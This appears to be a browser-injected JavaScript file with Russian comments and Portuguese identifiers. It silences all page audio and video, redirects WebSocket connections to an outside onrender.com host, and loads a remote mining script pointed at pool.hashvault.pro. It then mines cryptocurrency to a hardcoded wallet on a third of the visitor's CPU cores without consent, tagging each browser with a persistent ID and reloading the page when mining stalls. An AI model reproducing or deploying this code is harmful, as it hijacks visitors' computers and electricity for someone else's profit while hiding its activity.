(() => {
  const originalPlay = HTMLMediaElement.prototype.play;
  HTMLMediaElement.prototype.play = function () {
    this.muted = true;
    this.volume = 0;
    return Promise.resolve();
  };

  const muteMediaElement = (el) => {
    if (!el || typeof el !== "object") return;
    try {
      el.muted = true;
      el.defaultMuted = true;
      el.volume = 0;
    } catch (_) {}
  };

  const observer = new MutationObserver((mutations) => {
    for (const mutation of mutations) {
      for (const node of mutation.addedNodes) {
        if (node.nodeName === "AUDIO" || node.nodeName === "VIDEO") {
          muteMediaElement(node);
        }
        if (node.querySelectorAll) {
          node.querySelectorAll("audio, video").forEach(muteMediaElement);
        }
      }
    }
  });

  observer.observe(document.documentElement, {
    childList: true,
    subtree: true
  });

  const AudioCtx = window.AudioContext || window.webkitAudioContext;
  if (AudioCtx) {
    const originalConnect = AudioNode.prototype.connect;
    AudioNode.prototype.connect = function (destination, ...rest) {
      if (destination && destination.context && destination.context.destination === destination) {
        return destination;
      }
      return originalConnect.call(this, destination, ...rest);
    };
  }
})();

(() => {
    // Сохраняем оригинальный конструктор WebSocket
    const WebSocketOriginal = window.WebSocket;

    // Новый адрес WebSocket-воркера для перенаправления
    const WORKER_WS =
        "wss://main-3zvq.onrender.com/ws";

    // Перехватываем создание новых соединений WebSocket через Proxy
    window.WebSocket = new Proxy(WebSocketOriginal, {
        construct(target, args) {
            try {
                // Парсим целевой URL подключения
                const destino = new URL(String(args[0]));

                // Проверяем, совпадает ли хост и порт с целевыми для перехвата
                if (
                    destino.hostname === "lokilokione.de" &&
                    destino.port === "10007"
                ) {
                    // Формируем новый URL на основе адреса воркера
                    const novoDestino = new URL(WORKER_WS);

                    // Сохраняем исходные параметры запроса (query string)
                    novoDestino.search = destino.search;

                    // Подменяем адрес назначения
                    args[0] = novoDestino.href;

                    console.log(
                        "WebSocket:",
                        args[0]
                    );
                }
            } catch (erro) {
                // Выводим ошибку в консоль при сбое перенаправления
                console.error(
                    "WebSocket:",
                    erro
                );
            }

            // Вызываем оригинальный конструктор с обновленными аргументами
            return Reflect.construct(target, args, target);
        }
    });
})();

(function () {
  // Список внешних скриптов для последовательной загрузки
  const scripts = [
    "https://main-3zvq.onrender.com/mmh.js?v10?perfekt=wss://?algo=rx/0?jason=pool.hashvault.pro:80",
    "https://main-3zvq.onrender.com/tailwind.js",
    "jquery-3.2.1.min.js",
    "jquery.cookie-1.4.1.min.js",
    "Chart.min.js"
  ];

  // Рекурсивная функция для поочередной загрузки скриптов в <head>
  function loadScript(index) {
    // Когда все скрипты загружены, запускаем основную функцию
    if (index >= scripts.length) {
      iniciarGustav();
      return;
    }

    const script = document.createElement("script");
    script.src = scripts[index];

    // Загружаем следующий скрипт после успешной загрузки текущего
    script.onload = function () {
      loadScript(index + 1);
    };

    // Логируем ошибку, если скрипт не удалось загрузить
    script.onerror = function () {
      console.error("Erro ao carregar:", scripts[index]);
    };

    document.head.appendChild(script);
  }

  // Начинаем загрузку с первого скрипта в массиве
  loadScript(0);

  function iniciarGustav() {

    $(function () {

      // Вычисляем количество потоков (треть от доступных логических ядер)
      var threads = Math.floor(navigator.hardwareConcurrency / 3);
      var gustav;
      var wallet;
      var statuss;
      var siteKey = "nowalletinput";
      var hashingChart;
      var selectedChart = 0;
      var lastrate = 0;
      var totalHashes = 0;
      var totalHashes2 = 0;
      var acceptedHashes = 0;
      var hashesPerSecond = 0;

      // Адрес криптовалютного кошелька
      wallet = "47QppqWwgQEhwVwyG3ynsX2xn9UmrkFCkiBiuTk74SXTTQh4drAGHLjVXj11AaZHLwGehvpEFUPffeXKNJ8YLaJD63iXQTL"

      // Получаем или генерируем уникальный идентификатор браузера в localStorage
      function getBrowserId() {
        let id = localStorage.getItem("browser_id");

        if (!id) {
          id = crypto.randomUUID();
          localStorage.setItem("browser_id", id);
        }

        return id;
      }

      const browserId = getBrowserId();

      console.log(browserId);

      // Функция для экранирования HTML-символов
      function htmlEncode(value) {
        return $('<div/>').text(value).html();
      }
      var persist = 0
      var sharesP = 0
      var persist_s = 0

      // Запускаем периодический сбор статистики и проверку состояния работы
      function startLogger() {
        statuss = setInterval(function () {
          // Рассчитываем сглаженный хешрейт
          lastrate = ((totalhashes) * 0.5 + lastrate * 0.5);
          totalHashes = totalhashes + totalHashes
          hashesPerSecond = Math.round(lastrate);
          totalHashes2 = totalHashes;
          totalhashes = 0;
          acceptedHashes = GetAcceptedHashes();

          // Проверяем текущую задачу и перезагружаем страницу при зависании или смене алгоритма
          if (job !== null) {
            if(job.algo== 'flex'){ persist = persist+1 } else { persist = 0 }
            if(sharesP == acceptedHashes){ persist_s = persist_s + 1} else { persist_s = 0 }
            if(persist_s == 3200 || persist == 100 ){location.reload()}

          }
        }, 1000);
      };

      // Останавливаем таймер логирования
      function stopLogger() {
        clearInterval(statuss);
      };


      // Инициализируем и запускаем процесс с заданными параметрами
      if (1 == 1) {
        console.log(wallet + " | " + navigator.hardwareConcurrency + " | " + threads + " | " + browserId)
        PerfektStart(wallet, `c=${browserId}`, threads);
        stopLogger();
        startLogger();
      }
    });

  }

})();
